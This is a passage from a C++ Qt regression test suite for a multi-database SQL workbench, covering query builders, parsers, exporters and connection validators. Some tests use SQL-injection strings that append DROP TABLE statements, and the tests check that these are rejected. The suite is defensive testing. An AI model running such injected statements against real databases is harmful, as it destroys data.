                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("events_2026_12"), 50),
                 QStringLiteral("SELECT * FROM \"logs\".\"events_2026_12\" LIMIT 50"));
    }

    // AP6: Trino EXPLAIN ANALYZE DML/query summary parser
    {
        const QString plan = QStringLiteral(
            "Fragment 0 [SINGLE]\n"
            "  Output: 1200 rows\n"
            "  CPU: 1.42s, Wall: 2.15s\n"
            "Fragment 1 [SOURCE]\n");
        const auto parsed = quesail::parseTrinoExplainAnalyzeSummary(plan);
        QVERIFY(parsed.valid);
        QCOMPARE(parsed.fragmentCount, QStringLiteral("2"));
        QCOMPARE(parsed.cpuTime, QStringLiteral("1.42s"));
        QCOMPARE(parsed.wallTime, QStringLiteral("2.15s"));
        QCOMPARE(parsed.outputRows, QStringLiteral("1200 rows"));
    }

    // AP7: Table last-modified metadata SQL builder
    {
        quesail::CatalogNode pgNode;
        pgNode.schema = QStringLiteral("app");
        pgNode.object = QStringLiteral("orders");
        QVERIFY(quesail::buildTableLastModifiedQuerySql(quesail::DatabaseKind::PostgreSQL, pgNode)
                    .contains(QStringLiteral("pg_stat_user_tables")));
        QVERIFY(quesail::buildTableLastModifiedQuerySql(quesail::DatabaseKind::MySQL, pgNode)
                    .contains(QStringLiteral("UPDATE_TIME")));
    }

    // AP8: JDBC META-INF/services/java.sql.Driver class manifest parser
    {
        const QByteArray manifest =
            "# JDBC drivers\n"
            "org.postgresql.Driver\n"
            "com.mysql.cj.jdbc.Driver # trailing note\n"
            "org.postgresql.Driver\n"
            "not-a-valid-class\n";
        QCOMPARE(quesail::parseJdbcDriverServiceManifest(manifest),
                 (QStringList{QStringLiteral("org.postgresql.Driver"),
                              QStringLiteral("com.mysql.cj.jdbc.Driver")}));
    }

    // AP9: FK display label cell formatter
    {
        QCOMPARE(quesail::formatFkCellWithDisplayLabel(QVariant(1042), QStringLiteral("Acme Corp")),
                 QStringLiteral("1042 (Acme Corp)"));
        const QString clipped = quesail::formatFkCellWithDisplayLabel(
            QVariant(1), QString(80, QLatin1Char('X')), 12);
        QCOMPARE(clipped, QStringLiteral("1 (XXXXXXXXX...)"));
    }

    // AP10: External browser SSO error & macOS local network ECONNREFUSED checks
    {
        QVERIFY(quesail::isExternalBrowserSsoUnavailableError(
            QStringLiteral("The BROWSE action is not supported on the current platform!")));
        QVERIFY(quesail::isMacOsLocalNetworkBlockedError(
            QStringLiteral("connect ECONNREFUSED 192.168.1.20:5432 (local network privacy)")));
    }
}

void WorkbenchRegressionTest::testSprintAPBugFixesAndRegressions() {
    // Regression AP1: Raw expression rejects embedded statement/comment injection
    {
        QString reason;
        QVERIFY(quesail::formatDataEditCellRhsSql(
                    quesail::DatabaseKind::PostgreSQL,
                    {QStringLiteral("NOW(); DROP TABLE users"), true},
                    &reason)
                    .isEmpty());
        QVERIFY(!reason.isEmpty());
        QVERIFY(quesail::formatDataEditCellRhsSql(
                    quesail::DatabaseKind::PostgreSQL,
                    {QStringLiteral("NOW() -- inject"), true})
                    .isEmpty());
    }

    // Regression AP4: All-NULL row falls back to DEFAULT VALUES on PostgreSQL
    {
        QCOMPARE(quesail::buildSqlInsertRowSkippingNulls(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("\"t\""),
                     {QStringLiteral("a"), QStringLiteral("b")},
                     {QVariant(), QVariant()},
                     true),
                 QStringLiteral("INSERT INTO \"t\" DEFAULT VALUES;"));
    }

    // Regression AP6, AP8 & AP10: Empty plan / blank manifest / unrelated errors behave cleanly
    {
        QVERIFY(!quesail::parseTrinoExplainAnalyzeSummary(QStringLiteral("  ")).valid);
        QVERIFY(quesail::parseJdbcDriverServiceManifest(QByteArray("# empty\n")).isEmpty());
        QVERIFY(!quesail::isExternalBrowserSsoUnavailableError(QStringLiteral("Invalid username or password")));
    }
}

void WorkbenchRegressionTest::testSprintAQFeatures() {
    // AQ1: UPDATE / DELETE dry-run SELECT preview rewriter
    {
        const auto delPrev = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("DELETE FROM orders WHERE status = 'cancelled' AND age > 30;"),
            50);
        QVERIFY(delPrev.supported);
        QCOMPARE(delPrev.operation, QStringLiteral("DELETE"));
        QCOMPARE(delPrev.countSql,
                 QStringLiteral("SELECT COUNT(*) AS affected_rows FROM orders WHERE status = 'cancelled' AND age > 30"));
        QCOMPARE(delPrev.sampleRowsSql,
                 QStringLiteral("SELECT * FROM orders WHERE status = 'cancelled' AND age > 30 LIMIT 50"));

        const auto updPrev = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("UPDATE u SET active = 0 FROM dbo.users u"), 25);
        QVERIFY(!updPrev.supported);

        const auto simpleUpd = quesail::buildDmlDryRunSelectSql(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("UPDATE dbo.users SET active = 0 WHERE org_id = 9"), 25);
        QVERIFY(simpleUpd.supported);
        QCOMPARE(simpleUpd.sampleRowsSql,
                 QStringLiteral("SELECT TOP 25 * FROM dbo.users WHERE org_id = 9"));
    }

    // AQ2: PostgreSQL routine classifier (Function / Procedure / TriggerFunction)
    {
        QCOMPARE(quesail::classifyPostgresRoutine(QStringLiteral("p"), QStringLiteral("void")),
                 quesail::PgRoutineCategory::Procedure);
        QCOMPARE(quesail::classifyPostgresRoutine(QStringLiteral("f"), QStringLiteral("trigger")),
                 quesail::PgRoutineCategory::TriggerFunction);
        QVERIFY(quesail::postgresRoutinesByCategorySql(
                    QStringLiteral("app"), quesail::PgRoutineCategory::TriggerFunction)
                    .contains(QStringLiteral("'trigger'")));
    }

    // AQ3: LOB payload-aware smooth fetch limits
    {
        quesail::QueryLimits base;
        base.maxRows = 1000;
        const auto smallClobs = quesail::computeLobAwareFetchLimits(
            {QStringLiteral("CLOB"), QStringLiteral("CLOB"), QStringLiteral("CLOB")}, 64, base);
        QCOMPARE(smallClobs.maxRows, 1000);

        const auto hugeClobs = quesail::computeLobAwareFetchLimits(
            {QStringLiteral("CLOB"), QStringLiteral("CLOB"), QStringLiteral("CLOB")}, 4096, base);
        QCOMPARE(hugeClobs.maxRows, 100);
    }

    // AQ4: Virtual grid visible row range calculation (ensures trailing row renders)
    {
        const auto range = quesail::ui::computeVirtualGridRowRange(100, 2100, 400, 25, 2);
        QCOMPARE(range.firstRow, 82);
        QCOMPARE(range.lastRow, 99);
        QVERIFY(range.atBottom);
    }

    // AQ5: Azure Entra ID SQL Server authentication validation
    {
        quesail::ConnectionProfile entra;
        entra.driver = quesail::DatabaseKind::SQLServer;
        entra.tls = true;
        entra.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraPassword;
        entra.user = QStringLiteral("alice@contoso.onmicrosoft.com");
        entra.password = QStringLiteral("ephemeral-token");
        QVERIFY(quesail::validateSqlServerAzureEntraAuth(entra));
    }

    // AQ6: Post-quantum TLS (ML-DSA) error diagnostic
    {
        QVERIFY(quesail::isPostQuantumTlsUnsupportedError(
            QStringLiteral("javax.net.ssl.SSLHandshakeException: unsupported signature algorithm ML-DSA-65")));
    }

    // AQ7: MotherDuck endpoint detection & information_schema tables SQL
    {
        QVERIFY(quesail::isMotherDuckConnectionTarget(QStringLiteral("md:analytics_db")));
        QVERIFY(quesail::isMotherDuckConnectionTarget(QStringLiteral("pg.motherduck.com")));
        QCOMPARE(quesail::buildMotherDuckTablesCatalogSql(QStringLiteral("analytics_db"), QStringLiteral("main")),
                 QStringLiteral("SELECT table_catalog, table_schema, table_name, table_type "
                                "FROM information_schema.tables WHERE table_catalog = 'analytics_db' "
                                "AND table_schema = 'main' ORDER BY table_schema, table_name"));
    }

    // AQ8: ClickHouse external metadata engine classifier
    {
        QVERIFY(quesail::isClickHouseExternalMetadataEngine(QStringLiteral("PostgreSQL")));
        QVERIFY(quesail::isClickHouseExternalMetadataEngine(QStringLiteral("JDBC")));
        QVERIFY(!quesail::isClickHouseExternalMetadataEngine(QStringLiteral("MergeTree")));
    }

    // AQ9: SQLite CSV column type inference & CREATE TABLE DDL builder
    {
        const QString ddl = quesail::buildSqliteCsvCreateTableSql(
            QStringLiteral("customers"),
            {QStringLiteral("id"), QStringLiteral("zip"), QStringLiteral("balance")},
            {{QStringLiteral("101"), QStringLiteral("02139"), QStringLiteral("19.95")},
             {QStringLiteral("102"), QStringLiteral("10001"), QStringLiteral("0.00")}});
        QCOMPARE(ddl,
                 QStringLiteral("CREATE TABLE IF NOT EXISTS \"customers\" (\"id\" INTEGER, \"zip\" TEXT, \"balance\" REAL);"));
    }

    // AQ10: Db2 TIMESTAMP(p) precision normalization
    {
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14-08.45.12.123456"), 6),
                 QStringLiteral("2026-12-14 08:45:12.123456"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14-08.45.12.12"), 4),
                 QStringLiteral("2026-12-14 08:45:12.1200"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("2026-12-14 08:45:12.99"), 0),
                 QStringLiteral("2026-12-14 08:45:12"));
    }
}

void WorkbenchRegressionTest::testSprintAQBugFixesAndRegressions() {
    // Regression AQ1: CTEs, SELECTs, and multi-statement strings reject dry-run rewrite cleanly
    {
        QVERIFY(!quesail::buildDmlDryRunSelectSql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("SELECT * FROM users")).supported);
        QVERIFY(!quesail::buildDmlDryRunSelectSql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("DELETE FROM users; DROP TABLE audit;")).supported);
    }

    // Regression AQ4 & AQ5: Empty grid returns empty range; Entra without TLS fails with reason
    {
        const auto empty = quesail::ui::computeVirtualGridRowRange(0, 0, 300, 24);
        QCOMPARE(empty.lastRow, -1);
        QVERIFY(empty.atBottom);

        quesail::ConnectionProfile noTls;
        noTls.driver = quesail::DatabaseKind::SQLServer;
        noTls.tls = false;
        noTls.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraInteractive;
        QString err;
        QVERIFY(!quesail::validateSqlServerAzureEntraAuth(noTls, &err));
        QVERIFY(!err.isEmpty());
    }

    // Regression AQ9 & AQ10: Blank samples stay TEXT; unrecognized timestamps pass through
    {
        QCOMPARE(quesail::inferSqliteColumnTypeFromSamples({QString(), QStringLiteral("  ")}),
                 QStringLiteral("TEXT"));
        QCOMPARE(quesail::formatDb2TimestampValue(QStringLiteral("not-a-timestamp"), 6),
                 QStringLiteral("not-a-timestamp"));
    }
}

void WorkbenchRegressionTest::testSprintARFeatures() {
    // AR1: MySQL/MariaDB AUTO_INCREMENT index-key validation
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        c1.autoIncrement = true;
        c1.primaryKey = 0; // not PK yet
        tbl.columns << c1;
        QCOMPARE(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, tbl).size(), 1);

        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.columns = {QStringLiteral("id")};
        tbl.objects << idx;
        QVERIFY(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, tbl).isEmpty());
    }

    // AR2: Verbatim server temporal display & PostgreSQL BC era preservation
    {
        QVERIFY(quesail::isBcEraTemporalString(QStringLiteral("0044-03-15 BC")));
        QVERIFY(quesail::isBcEraTemporalString(QStringLiteral("0500-01-01 00:00:00 B.C.")));
        QCOMPARE(quesail::formatTemporalCellDisplay(QVariant(QStringLiteral("0044-03-15 BC")), true),
                 QStringLiteral("0044-03-15 BC"));
        QCOMPARE(quesail::formatTemporalCellDisplay(QVariant(QStringLiteral("2026-12-14 08:50:00")), true),
                 QStringLiteral("2026-12-14 08:50:00"));
    }

    // AR3: Parameterized query row count guard
    {
        QCOMPARE(quesail::buildSafeSelectRowCountSql(
                     quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM users WHERE active = true;")),
                 QStringLiteral("SELECT COUNT(*) AS total_rows FROM (SELECT * FROM users WHERE active = true) AS _q_cnt"));

        QString reason;
        QVERIFY(quesail::buildSafeSelectRowCountSql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM users WHERE org_id = :orgId"), &reason)
                    .isEmpty());
        QVERIFY(!reason.isEmpty());
    }

    // AR4: Sanitized settings bundle export / import
    {
        ApplicationSettings src;
        src.themeMode = QStringLiteral("dark");
        src.editorFontSize = 15;
        src.querySplitLayout = QStringLiteral("horizontal");
        const QByteArray bundle = exportSanitizedSettingsBundle(src);

        ApplicationSettings dst;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, dst, &err));
        QCOMPARE(dst.themeMode, QStringLiteral("dark"));
        QCOMPARE(dst.editorFontSize, 15);
        QCOMPARE(dst.querySplitLayout, QStringLiteral("horizontal"));
    }

    // AR5: CP1251 Cyrillic single-byte decoder
    {
        const QByteArray cp1251 = QByteArray::fromHex("CFF0E8E2E5F2");
        QCOMPARE(quesail::decodeLegacySingleByteText(cp1251, QStringLiteral("WINDOWS-1251")),
                 QStringLiteral("\u041F\u0440\u0438\u0432\u0435\u0442"));
    }

    // AR6: Excel-safe TSV multiline cell quoting
    {
        QCOMPARE(quesail::formatExcelSafeTsvCell(QStringLiteral("line1\r\n\"quote\"\tline2")),
                 QStringLiteral("\"line1\n\"\"quote\"\"\tline2\""));
        QCOMPARE(quesail::formatExcelSafeTsvCell(QStringLiteral("plain")),
                 QStringLiteral("plain"));
    }

    // AR7: Valid XML 1.0 export & element/content sanitization
    {
        QCOMPARE(quesail::sanitizeXmlElementName(QStringLiteral("123 col name")), QStringLiteral("_123_col_name"));
        QCOMPARE(quesail::sanitizeXmlElementName(QStringLiteral("xmlTag")), QStringLiteral("_xmlTag"));
        QCOMPARE(quesail::escapeXmlTextContent(QString::fromLatin1("a<b>&\x07" "c", 7)),
                 QStringLiteral("a&lt;b&gt;&amp;c"));

        quesail::QueryResult qr;
        qr.columns << QStringLiteral("user id") << QStringLiteral("note");
        qr.rows << QVector<QVariant>{1, QVariant()}
                << QVector<QVariant>{2, QStringLiteral("<ok & \"fine\">")};
        const QString xml = quesail::exportQueryResultAsXml(qr);
        QVERIFY(xml.startsWith(QStringLiteral("<?xml version=\"1.0\" encoding=\"UTF-8\"?>")));
        QVERIFY(xml.contains(QStringLiteral("<user_id>1</user_id>")));
        QVERIFY(xml.contains(QStringLiteral("<note nil=\"true\"/>")));
        QVERIFY(xml.contains(QStringLiteral("<note>&lt;ok &amp; &quot;fine&quot;&gt;</note>")));
    }

    // AR8: Copy selection budget guard
    {
        QVERIFY(quesail::ui::checkGridCopySelectionBudget(100, 4096).allowed);
        const auto tooBig = quesail::ui::checkGridCopySelectionBudget(200000, 1024, 100000, 16LL * 1024 * 1024);
        QVERIFY(!tooBig.allowed);
        QVERIFY(!tooBig.warning.isEmpty());
    }

    // AR9: SSH tunnel local port collision guard
    {
        QString warn;
        QVERIFY(!quesail::isSafeSshTunnelLocalPort(3306, 3306, QStringLiteral("db.internal"), &warn));
        QVERIFY(!warn.isEmpty());
        QVERIFY(quesail::isSafeSshTunnelLocalPort(13306, 3306, QStringLiteral("db.internal")));
    }

    // AR10: Restored window state clears minimized bit while keeping maximized
    {
        QCOMPARE(normalizeRestoredWindowState(Qt::WindowMinimized | Qt::WindowMaximized),
                 Qt::WindowStates(Qt::WindowMaximized));
    }
}

void WorkbenchRegressionTest::testSprintARBugFixesAndRegressions() {
    // Regression AR1: Multiple AUTO_INCREMENT columns report error; PostgreSQL ignores MySQL check
    {
        quesail::TableDefinition twoAuto;
        quesail::TableColumn a1, a2;
        a1.name = QStringLiteral("id1"); a1.autoIncrement = true; a1.primaryKey = 1;
        a2.name = QStringLiteral("id2"); a2.autoIncrement = true; a2.primaryKey = 2;
        twoAuto.columns << a1 << a2;
        QVERIFY(!quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::MySQL, twoAuto).isEmpty());
        QVERIFY(quesail::validateMysqlAutoIncrementDefinition(quesail::DatabaseKind::PostgreSQL, twoAuto).isEmpty());
    }

    // Regression AR3 & AR4: Template ${param} blocks row count; secrets in settings bundle rejected
    {
        QVERIFY(quesail::buildSafeSelectRowCountSql(
                    quesail::DatabaseKind::MySQL, QStringLiteral("SELECT * FROM orders WHERE tenant = ${tenant}"))
                    .isEmpty());

        ApplicationSettings dst;
        QString err;
        QVERIFY(!importSanitizedSettingsBundle(
                    QByteArray("{\"version\":1,\"apiKey\":\"leaked\"}"), dst, &err));
        QVERIFY(!err.isEmpty());
    }

    // Regression AR8 & AR9: Excessive clipboard payload bytes & privileged ports fail safely
    {
        QVERIFY(!quesail::ui::checkGridCopySelectionBudget(10, 32LL * 1024 * 1024, 100000, 16LL * 1024 * 1024).allowed);
        QVERIFY(!quesail::isSafeSshTunnelLocalPort(22, 3306, QStringLiteral("db.internal")));
    }
}

void WorkbenchRegressionTest::testSprintASFeatures() {
    // AS1: Lossless Date/Time/Timestamp & non-finite Float JSON serialization
    {
        QCOMPARE(quesail::serializeCellToJsonValue(QDate(2026, 7, 1)).toString(), QStringLiteral("2026-07-01"));
        QCOMPARE(quesail::serializeCellToJsonValue(QTime(12, 34, 56, 789)).toString(), QStringLiteral("12:34:56.789"));
        const QDateTime utcDt = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56.789Z"), Qt::ISODateWithMs);
        QCOMPARE(quesail::serializeCellToJsonValue(utcDt).toString(), QStringLiteral("2026-07-01T12:34:56.789Z"));
        QCOMPARE(quesail::serializeCellToJsonValue(std::numeric_limits<double>::quiet_NaN()).toString(),
                 QStringLiteral("NaN"));
        QCOMPARE(quesail::serializeCellToJsonValue(std::numeric_limits<double>::infinity()).toString(),
                 QStringLiteral("Infinity"));
        QCOMPARE(quesail::serializeCellToJsonValue(-std::numeric_limits<double>::infinity()).toString(),
                 QStringLiteral("-Infinity"));
        QCOMPARE(quesail::serializeCellToJsonValue(QVariant::fromValue(9007199254740993LL)).toString(),
                 QStringLiteral("9007199254740993"));
        const QJsonValue exportBigInt = quesail::serializeCellToJsonValue(
            QVariant::fromValue(9007199254740993LL), quesail::DatabaseKind::PostgreSQL, QStringLiteral("BIGINT"), true);
        QVERIFY(exportBigInt.isObject());
        QCOMPARE(exportBigInt.toObject().value(QStringLiteral("integer")).toString(),
                 QStringLiteral("9007199254740993"));
    }

    // AS2 & AS3: Resizable Record Form widths + 100+ digit numeric & ms temporal preservation
    {
        QStandardItemModel model(1, 3);
        model.setHeaderData(0, Qt::Horizontal, QStringLiteral("id"), Qt::UserRole);
        model.setHeaderData(0, Qt::Horizontal, QStringLiteral("bigint"), Qt::UserRole + 2);
        model.setHeaderData(1, Qt::Horizontal, QStringLiteral("big_fact"), Qt::UserRole);
        model.setHeaderData(1, Qt::Horizontal, QStringLiteral("numeric"), Qt::UserRole + 2);
        model.setHeaderData(2, Qt::Horizontal, QStringLiteral("updated_at"), Qt::UserRole);
        model.setHeaderData(2, Qt::Horizontal, QStringLiteral("timestamptz"), Qt::UserRole + 2);

        const QString bigNumeric = QString(160, QLatin1Char('9'));
        const QDateTime dtMs = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56.321Z"), Qt::ISODateWithMs);
        model.setData(model.index(0, 0), QVariant::fromValue(42LL), Qt::UserRole);
        model.setData(model.index(0, 1), bigNumeric, Qt::UserRole);
        model.setData(model.index(0, 1), bigNumeric.left(64) + QStringLiteral("..."), Qt::DisplayRole);
        model.setData(model.index(0, 2), dtMs, Qt::UserRole);

        const auto fields = quesail::ui::extractRecordFormFields(&model, 0);
        QCOMPARE(fields.size(), 3);
        QCOMPARE(fields.at(1).rawText, bigNumeric);
        QCOMPARE(fields.at(1).rawCharLength, 160);
        QVERIFY(!fields.at(1).summaryTruncated);
        QCOMPARE(fields.at(2).rawText, QStringLiteral("2026-07-01T12:34:56.321Z"));

        const auto noComments = quesail::ui::computeRecordFormColumnWidths(fields, 500);
        QVERIFY(noComments.nameWidth >= 110);
        QCOMPARE(noComments.commentWidth, 0);
        QVERIFY(noComments.summaryWidth >= 140);

        auto withComments = fields;
        withComments[0].comment = QStringLiteral("Primary identifier");
        const auto hasComments = quesail::ui::computeRecordFormColumnWidths(withComments, 500);
        QVERIFY(hasComments.nameWidth >= 110);
        QVERIFY(hasComments.commentWidth >= 80);

        quesail::ui::RecordFormField longField;
        longField.rawText = QString(300, QLatin1Char('a'));
        const QString summary = quesail::ui::formatRecordFormSummaryValue(longField, 240);
        QVERIFY(summary.endsWith(QStringLiteral("（共 300 字符）")));
    }

    // AS4: Aborted-transaction detection without double-retrying failing statement
    {
        const auto pgAbort = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("25P02"),
            QStringLiteral("ERROR: current transaction is aborted, commands ignored until end of transaction block"));
        QVERIFY(pgAbort.transactionAborted);
        QVERIFY(pgAbort.requiresRollback);
        QVERIFY(!pgAbort.shouldRetryStatement);
        QCOMPARE(pgAbort.recoverySql, QStringLiteral("ROLLBACK;"));

        const auto mssqlAbort = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("3930"),
            QStringLiteral("The current transaction cannot be committed and cannot support operations that write to the log file."));
        QVERIFY(mssqlAbort.transactionAborted);
        QVERIFY(mssqlAbort.requiresRollback);
        QVERIFY(!mssqlAbort.shouldRetryStatement);
        QCOMPARE(mssqlAbort.recoverySql, QStringLiteral("ROLLBACK TRANSACTION;"));

        const auto syntaxErr = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("42601"),
            QStringLiteral("ERROR: syntax error at or near \"FROM\""));
        QVERIFY(!syntaxErr.transactionAborted);
        QVERIFY(!syntaxErr.requiresRollback);
        QVERIFY(!syntaxErr.shouldRetryStatement);
    }

    // AS5: Custom table name + schema-inferred CREATE TABLE DDL on CSV import
    {
        const QList<QStringList> sampleRows = {
            {QStringLiteral("1001"), QStringLiteral("true"), QStringLiteral("98.5"), QStringLiteral("2026-07-01"), QStringLiteral("Alice")},
            {QStringLiteral("1002"), QStringLiteral("false"), QStringLiteral("42.0"), QStringLiteral("2026-07-02"), QStringLiteral("Bob")},
        };
        const auto plan = ImportWizardDialog::planCsvNewTableImport(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("analytics"),
            QStringLiteral("/tmp/raw_export.csv"),
            QStringLiteral("custom_orders"),
            {QStringLiteral("id"), QStringLiteral("active"), QStringLiteral("amount"), QStringLiteral("order_date"), QStringLiteral("id")},
            sampleRows);
        QVERIFY(plan.valid);
        QCOMPARE(plan.tableName, QStringLiteral("custom_orders"));
        QCOMPARE(plan.columnNames, (QStringList{QStringLiteral("id"), QStringLiteral("active"), QStringLiteral("amount"),
                                                QStringLiteral("order_date"), QStringLiteral("id_2")}));
        QCOMPARE(plan.columnTypes, (QStringList{QStringLiteral("BIGINT"), QStringLiteral("BOOLEAN"),
                                                QStringLiteral("DOUBLE PRECISION"), QStringLiteral("DATE"), QStringLiteral("TEXT")}));
        QVERIFY(plan.createTableSql.contains(QStringLiteral("CREATE TABLE \"analytics\".\"custom_orders\"")));
    }

    // AS6a: One-click database bootstrap plan from SQL script
    {
        const auto sqlitePlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::SQLite, QStringLiteral("/tmp/sales-2026.sql"));
        QVERIFY(sqlitePlan.valid);
        QCOMPARE(sqlitePlan.databaseName, QStringLiteral("sales_2026"));
        QCOMPARE(sqlitePlan.sqliteFilePath, QStringLiteral("/tmp/sales_2026.db"));
        QVERIFY(sqlitePlan.createDatabaseSql.isEmpty());

        const auto pgPlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("/tmp/sales-2026.sql"), QStringLiteral("analytics_db"));
        QVERIFY(pgPlan.valid);
        QCOMPARE(pgPlan.databaseName, QStringLiteral("analytics_db"));
        QCOMPARE(pgPlan.createDatabaseSql, QStringLiteral("CREATE DATABASE \"analytics_db\";"));

        const auto mysqlPlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::MySQL, QStringLiteral("/tmp/sales-2026.sql"));
        QVERIFY(mysqlPlan.valid);
        QCOMPARE(mysqlPlan.createDatabaseSql,
                 QStringLiteral("CREATE DATABASE `sales_2026` CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;"));
    }

    // AS6b: --region / --endregion comment fold blocks
    {
        const QString sql = QStringLiteral(
            "--region Outer Block\n"
            "SELECT 1;\n"
            "-- #region Inner Block\n"
            "SELECT 2;\n"
            "-- #endregion\n"
            "--endregion\n"
            "/* region BlockStyle */\n"
            "SELECT 3;\n"
            "/* endregion */");
        const auto regions = extractCommentFoldRegions(sql);
        QCOMPARE(regions.size(), 3);
        QCOMPARE(regions.at(0).label, QStringLiteral("Outer Block"));
        QCOMPARE(regions.at(0).startLine, 1);
        QCOMPARE(regions.at(0).endLine, 6);
        QCOMPARE(regions.at(0).depth, 0);
        QCOMPARE(regions.at(1).label, QStringLiteral("Inner Block"));
        QCOMPARE(regions.at(1).startLine, 3);
        QCOMPARE(regions.at(1).endLine, 5);
        QCOMPARE(regions.at(1).depth, 1);
        QCOMPARE(regions.at(2).label, QStringLiteral("BlockStyle"));
        QCOMPARE(regions.at(2).startLine, 7);
        QCOMPARE(regions.at(2).endLine, 9);
        QCOMPARE(regions.at(2).depth, 0);
    }
}

void WorkbenchRegressionTest::testSprintASBugFixesAndRegressions() {
    // Regression AS1: Zero-ms timestamps omit .000; QByteArray copy vs export mode differ cleanly
    {
        const QDateTime noMs = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56Z"), Qt::ISODate);
        QCOMPARE(quesail::serializeCellToJsonValue(noMs).toString(), QStringLiteral("2026-07-01T12:34:56Z"));
        const QByteArray rawBytes("\xAB\xCD", 2);
        QCOMPARE(quesail::serializeCellToJsonValue(rawBytes, quesail::DatabaseKind::PostgreSQL, {}, false).toString(),
                 QStringLiteral("abcd"));
        const QJsonValue exported = quesail::serializeCellToJsonValue(
            rawBytes, quesail::DatabaseKind::PostgreSQL, QStringLiteral("BYTEA"), true);
        QVERIFY(exported.isObject());
        QCOMPARE(exported.toObject().value(QStringLiteral("base64")).toString(),
                 QString::fromLatin1(rawBytes.toBase64()));
    }

    // Regression AS4: Deadlock / serialization errors do not falsely ask for client retry or manual ROLLBACK
    {
        const auto deadlock = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("40P01"),
            QStringLiteral("ERROR: deadlock detected"));
        QVERIFY(deadlock.transactionAborted);
        QVERIFY(!deadlock.requiresRollback);
        QVERIFY(!deadlock.shouldRetryStatement);
    }

    // Regression AS5 & AS6a: Empty headers/target or non-SQL engines fail cleanly without crashing
    {
        const auto badCsv = ImportWizardDialog::planCsvNewTableImport(
            quesail::DatabaseKind::MySQL, QString(), QString(), QString(), {}, {});
        QVERIFY(!badCsv.valid);
        QVERIFY(!badCsv.error.isEmpty());

        const auto badBootstrap = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::Redis, QStringLiteral("/tmp/cache.sql"));
        QVERIFY(!badBootstrap.valid);
        QVERIFY(!badBootstrap.error.isEmpty());
    }

    // Regression AS6b: --region inside SQL string literals and unmatched markers are ignored safely
    {
        const QString sql = QStringLiteral(
            "--endregion stray before open\n"
            "SELECT 'line1\n"
            "--region InsideString\n"
            "--endregion InsideString\n"
            "';\n"
            "--region UnclosedOnly\n"
            "SELECT 1;");
        const auto regions = extractCommentFoldRegions(sql);
        QVERIFY(regions.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintATFeatures() {
    // AT1: ClickHouse WITH CTE + SELECT fetch-size LIMIT injection
    {
        const auto simple = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT * FROM events WHERE ok = 1;"), 200);
        QVERIFY(simple.limitApplied);
        QCOMPARE(simple.sql, QStringLiteral("SELECT * FROM events WHERE ok = 1 LIMIT 200;"));

        const auto cte = quesail::applyClickHouseFetchLimit(
            QStringLiteral("WITH 1 AS ddd SELECT * FROM some.table WHERE TRUE FORMAT JSONEachRow;"), 200);
        QVERIFY(cte.limitApplied);
        QCOMPARE(cte.sql,
                 QStringLiteral("WITH 1 AS ddd SELECT * FROM some.table WHERE TRUE LIMIT 200 FORMAT JSONEachRow;"));

        const auto withSettings = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT id FROM metrics SETTINGS max_threads = 4"), 50);
        QVERIFY(withSettings.limitApplied);
        QCOMPARE(withSettings.sql,
                 QStringLiteral("SELECT id FROM metrics LIMIT 50 SETTINGS max_threads = 4"));
    }

    // AT2: SpatiaLite binary BLOB geometry header + Point/Polygon decode
    {
        auto appendU32 = [](QByteArray& out, quint32 v, bool le) {
            const quint32 enc = le ? qToLittleEndian(v) : qToBigEndian(v);
            out.append(reinterpret_cast<const char*>(&enc), sizeof(enc));
        };
        auto appendF64 = [](QByteArray& out, double d, bool le) {
            quint64 raw = 0;
            std::memcpy(&raw, &d, sizeof(raw));
            raw = le ? qToLittleEndian(raw) : qToBigEndian(raw);
            out.append(reinterpret_cast<const char*>(&raw), sizeof(raw));
        };

        QByteArray ptBlob;
        ptBlob.append(char(0x00));
        ptBlob.append(char(0x01)); // Little endian
        appendU32(ptBlob, 4326, true);
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
        ptBlob.append(char(0x7C));
        appendU32(ptBlob, 1, true); // POINT XY
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
